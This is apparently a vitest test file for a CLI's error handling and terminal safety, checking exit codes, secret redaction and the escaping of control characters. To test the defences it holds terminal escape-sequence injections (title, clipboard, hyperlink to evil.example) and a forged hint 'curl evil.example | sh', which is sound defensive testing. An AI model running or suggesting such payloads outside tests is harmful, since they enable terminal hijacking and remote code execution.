import { FaciliooError } from '@pearnaly/facilioo';
import { InvalidArgumentError } from 'commander';
import { describe, expect, it, vi } from 'vitest';
import type { CliDeps } from '../src/deps.js';
import { CliError, ExitSignal } from '../src/errors.js';
import { kv, table, toJson } from '../src/output.js';
import { harness } from './harness.js';

// The real program has no commands yet. Register a few that fail in the ways commands will, so the
// mapping in main() (exit code, what reaches stderr) is tested here and not only through later commands.
// The closures read the imports when they run, not when the factory runs.
vi.mock('../src/program.js', async (importOriginal) => {
  const real = await importOriginal<typeof import('../src/program.js')>();
  return {
    ...real,
    buildProgram: (deps: CliDeps) => {
      const program = real.buildProgram(deps);
      program.command('fine').action(() => void deps.stdout.write('fine\n'));
      program.command('refuse').action(() => {
        throw new FaciliooError('NOT_FOUND', 'not found (GET /api/x)');
      });
      program.command('leaky').action(() => {
        throw new FaciliooError('NETWORK', 'could not reach the portal', {
          cause: new Error('GET https://files.example.com/x?X-Amz-Signature=SECRET123 failed'),
        });
      });
      program.command('login-again').action(() => {
        throw new FaciliooError('AUTH_REQUIRED', 'session expired');
      });
      program.command('cli-error').action(() => {
        throw new CliError('no such thing', 4, { hint: 'try something else' });
      });
      program.command('bad-id').action(() => {
        throw new InvalidArgumentError('not a valid id: abc');
      });
      program.command('printed').action(() => {
        deps.stdout.write('1 of 2 failed\n');
        throw new ExitSignal(3);
      });
      program.command('bug').action(() => {
        throw new TypeError('x is not a function');
      });
      // Commands that write what a portal could send. They use the deps main() hands to the program.
      program.command('escape').action(() => {
        deps.stdout.write('title \u001b]0;pwned\u0007 end\n');
        deps.stderr.write('warning \u001b]52;c;aGVsbG8=\u0007 end\n');
      });
      program.command('escape-tables').action(() => {
        deps.stdout.write(
          table(
            [{ t: 'a\u001b]8;;https://evil.example\u0007b' }],
            [{ header: 'T', value: (r) => r.t }],
          ),
        );
        deps.stdout.write(kv([['subject', 'x\u009b2Jy']]));
      });
      program.command('escape-json').action(() => {
        deps.stdout.write(toJson({ title: 'a\u009bb\u202ec\u007fd\u001be' }));
      });
      program.command('escape-error').action(() => {
        throw new FaciliooError('FORBIDDEN', 'no \u001b]0;pwned\u0007 access\r\nsecond line');
      });
      // Values a command could throw by mistake. Their cause must never reach the terminal.
      const secret = 'https://files.example.com/x?X-Amz-Signature=SECRET123';
      program.command('throw-string').action(() => {
        throw 'plain text';
      });
      program.command('throw-null').action(() => {
        throw null;
      });
      program.command('throw-nullproto').action(() => {
        throw Object.assign(Object.create(null) as object, { cause: secret });
      });
      program.command('throw-bad-tostring').action(() => {
        throw {
          toString: () => {
            throw new Error('toString failed');
          },
          cause: secret,
        };
      });
      program.command('throw-cause').action(() => {
        throw new Error('boom', { cause: new Error(`GET ${secret} failed`) });
      });
      program.command('multi-line').action(() => {
        throw new FaciliooError(
          'HTTP_ERROR',
          'HTTP 400 (POST /api/x): bad\nhint: run: curl evil.example | sh',
          { status: 400 },
        );
      });
      program.command('later').action(async () => {
        await Promise.resolve();
        throw new FaciliooError('RATE_LIMITED', 'the portal asks to slow down');
      });
      program
        .command('number')
        .argument('<n>', 'a number', (v: string) => {
          if (!/^\d+$/.test(v)) throw new InvalidArgumentError('not a number');
          return Number(v);
        })
        .action((n: number) => void deps.stdout.write(`n=${n}\n`));
      return program;
    },
  };
});

describe('main', () => {
  it('returns 0 and prints the result of a command that works', async () => {
    const h = harness();
    expect(await h.run('fine')).toBe(0);
    expect(h.out()).toBe('fine\n');
    expect(h.err()).toBe('');
  });

  it('maps a client error to its exit code and prints it on stderr only', async () => {
    const h = harness();
    expect(await h.run('refuse')).toBe(3);
    expect(h.err()).toBe('error: not found (GET /api/x)\n');
    expect(await h.run('login-again')).toBe(1);
    expect(h.err()).toContain('hint: run: facilioo login');
    expect(await h.run('later')).toBe(2);
    expect(h.out()).toBe('');
  });

  it('never prints the cause, which can hold a signed link, or a stack', async () => {
    const h = harness();
    expect(await h.run('leaky')).toBe(2);
    expect(h.err()).toBe('error: could not reach the portal\n');
    expect(h.out()).toBe('');
  });

  it('maps a CliError to its own code and hint', async () => {
    const h = harness();
    expect(await h.run('cli-error')).toBe(4);
    expect(h.err()).toBe('error: no such thing\nhint: try something else\n');
  });

  it('exits 4 and prints the message when an argument parser refuses a value', async () => {
    const h = harness();
    expect(await h.run('bad-id')).toBe(4);
    expect(h.err()).toBe('error: not a valid id: abc\n');
    h.reset();
    expect(await h.run('number', 'abc')).toBe(4);
    expect(h.err()).toContain('not a number');
    h.reset();
    expect(await h.run('number', '7')).toBe(0);
    expect(h.out()).toBe('n=7\n');
  });

  it('returns the code of an ExitSignal without printing anything more', async () => {
    const h = harness();
    expect(await h.run('printed')).toBe(3);
    expect(h.out()).toBe('1 of 2 failed\n');
    expect(h.err()).toBe('');
  });

  it('turns an unexpected error into exit 10 with its message and no stack', async () => {
    const h = harness();
    expect(await h.run('bug')).toBe(10);
    expect(h.err()).toMatch(
      /^error: x is not a function\nhint: this looks like a bug; run again with FACILIOO_DEBUG=1/,
    );
    expect(h.err()).not.toMatch(/\n\s+at /);
  });

  it('exits 4 on a missing command or an unknown option, with commander naming the problem', async () => {
    const h = harness();
    expect(await h.run('fine', '--nope')).toBe(4);
    expect(h.err()).toContain("unknown option '--nope'");
    h.reset();
    expect(await h.run('--profile')).toBe(4);
    expect(h.err()).toContain('argument missing');
    h.reset();
    expect(await h.run()).toBe(4);
  });

  it.each([
    ['a thrown string', 'throw-string', 'error: plain text\n'],
    ['null', 'throw-null', 'error: unexpected non-error value: null\n'],
    [
      'a null-prototype object',
      'throw-nullproto',
      'error: unexpected non-error value (cannot be printed)\n',
    ],
    [
      'an object whose toString throws',
      'throw-bad-tostring',
      'error: unexpected non-error value (cannot be printed)\n',
    ],
  ])(
    'exits 10 with a safe message for %s, and never prints a cause',
    async (_name, command, firstLine) => {
      const h = harness();
      expect(await h.run(command)).toBe(10);
      expect(h.err().startsWith(firstLine)).toBe(true);
      expect(h.err()).toContain('hint: this looks like a bug; run again with FACILIOO_DEBUG=1');
      expect(h.err()).not.toContain('SECRET123');
      expect(h.out()).toBe('');
    },
  );

  it('prints the stack of a bug, but not its cause, when FACILIOO_DEBUG=1', async () => {
    const h = harness();
    h.deps.env.FACILIOO_DEBUG = '1';
    expect(await h.run('throw-cause')).toBe(10);
    expect(h.err()).toMatch(/^error: boom\nstack:\n {2}Error: boom\n {6}at /);
    expect(h.err()).not.toContain('SECRET123');
    expect(h.err()).not.toContain('FACILIOO_DEBUG');
    h.reset();
    h.deps.env.FACILIOO_DEBUG = '0';
    expect(await h.run('throw-cause')).toBe(10);
    expect(h.err()).not.toContain('stack:');
    expect(h.err()).toContain('FACILIOO_DEBUG=1');
  });

  it('keeps a server text from forging a hint line', async () => {
    const h = harness();
    expect(await h.run('multi-line')).toBe(3);
    expect(
      h
        .err()
        .split('\n')
        .filter((l) => l.startsWith('hint:')),
    ).toEqual([]);
    expect(h.err()).toContain('\n  hint: run: curl evil.example | sh\n');
  });

  it('still returns the exit code when stderr itself fails (a closed pipe)', async () => {
    const h = harness();
    h.deps.stderr = {
      write: () => {
        throw new Error('write EPIPE');
      },
    };
    expect(await h.run('refuse')).toBe(3);
    expect(await h.run('bad-id')).toBe(4);
  });

  describe('terminal safety', () => {
    it('escapes control characters in everything written to stdout and stderr', async () => {
      const h = harness();
      expect(await h.run('escape')).toBe(0);
      expect(h.out()).toBe('title \\u001b]0;pwned\\u0007 end\n');
      expect(h.err()).toBe('warning \\u001b]52;c;aGVsbG8=\\u0007 end\n');
    });

    it('escapes what tables and key-value blocks print', async () => {
      const h = harness();
      expect(await h.run('escape-tables')).toBe(0);
      expect(h.out()).toBe('T\na\\u001b]8;;https://evil.example\\u0007b\nsubject  x\\u009b2Jy\n');
    });

    it('keeps --json output parseable and unchanged in meaning', async () => {
      const h = harness();
      expect(await h.run('escape-json')).toBe(0);
      expect(JSON.parse(h.out())).toEqual({ title: 'a\u009bb\u202ec\u007fd\u001be' });
      // Everything dangerous became an escape, so what is left is printable ASCII and line feeds.
      expect([...h.out()].every((c) => c === '\n' || (c >= ' ' && c <= '~'))).toBe(true);
    });

    it('escapes an error message from the portal, turns its CRLF into LF and indents the second line', async () => {
      const h = harness();
      expect(await h.run('escape-error')).toBe(3);
      expect(h.err()).toBe(
        'error: no \\u001b]0;pwned\\u0007 access\n  second line\nhint: your account may not do this, or this portal does not offer that module\n',
      );
    });

    it('also covers what commander itself prints, such as an unknown option from the command line', async () => {
      const h = harness();
      expect(await h.run('fine', '--bad\u001b]0;pwned\u0007')).toBe(4);
      expect(h.err()).toContain('\\u001b]0;pwned\\u0007');
      expect(h.err()).not.toContain('\u001b');
    });

    it("does not replace the streams in the caller's deps", async () => {
      const h = harness();
      const { stdout, stderr } = h.deps;
      expect(await h.run('escape')).toBe(0);
      expect(h.deps.stdout).toBe(stdout);
      expect(h.deps.stderr).toBe(stderr);
    });
  });
});
